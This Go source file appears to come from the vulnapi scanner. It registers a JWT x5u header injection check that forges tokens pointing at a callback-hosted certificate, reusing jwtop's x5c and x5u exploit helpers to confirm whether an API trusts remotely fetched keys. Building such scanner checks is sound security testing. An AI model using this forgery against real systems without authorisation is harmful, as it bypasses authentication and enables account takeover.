// Package x5uinjection runs jwtop's x5u header injection as a vulnapi check,
// confirmed through the callback endpoint.
package x5uinjection

import (
	"encoding/base64"
	"encoding/pem"
	"errors"

	x5uinjection "github.com/cerberauth/jwtop/jwt/crack/checks/x5u_injection"
	"github.com/cerberauth/jwtop/jwt/exploit"
	"github.com/cerberauth/vulnapi/scan"
	"github.com/cerberauth/vulnapi/scan/broken_authentication/jwt/callbackcheck"
	jwtlib "github.com/golang-jwt/jwt/v5"
)

var Def = x5uinjection.Def

var Check = callbackcheck.New(x5uinjection.Check, callbackcheck.Injection{
	Header:      "x5u",
	Path:        "/.well-known/cert.pem",
	ContentType: "application/x-pem-file",
	Forge:       forge,
})

func forge(token string, method jwtlib.SigningMethod, key any, keyURL string) (string, []byte, error) {
	forged, err := exploit.X5UInjectionWithKey(token, method, key, keyURL)
	if err != nil {
		return "", nil, err
	}

	// jwtop issues the certificate of the key: take it from an x5c injection
	embedded, err := exploit.X5CInjectionWithKey(token, method, key)
	if err != nil {
		return "", nil, err
	}
	var header struct {
		X5C []string `json:"x5c"`
	}
	if err := callbackcheck.TokenHeader(embedded, &header); err != nil {
		return "", nil, err
	}
	if len(header.X5C) == 0 {
		return "", nil, errors.New("no x5c in the forged token")
	}
	certificate, err := base64.StdEncoding.DecodeString(header.X5C[0])
	if err != nil {
		return "", nil, err
	}

	return forged, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: certificate}), nil
}

// Registrations declares the check to the scans.
var Registrations = []scan.Registration{{Check: Check, Targets: scan.KindAPI, Auth: scan.AuthJWT, Aliases: []string{"x5uinjection"}}}
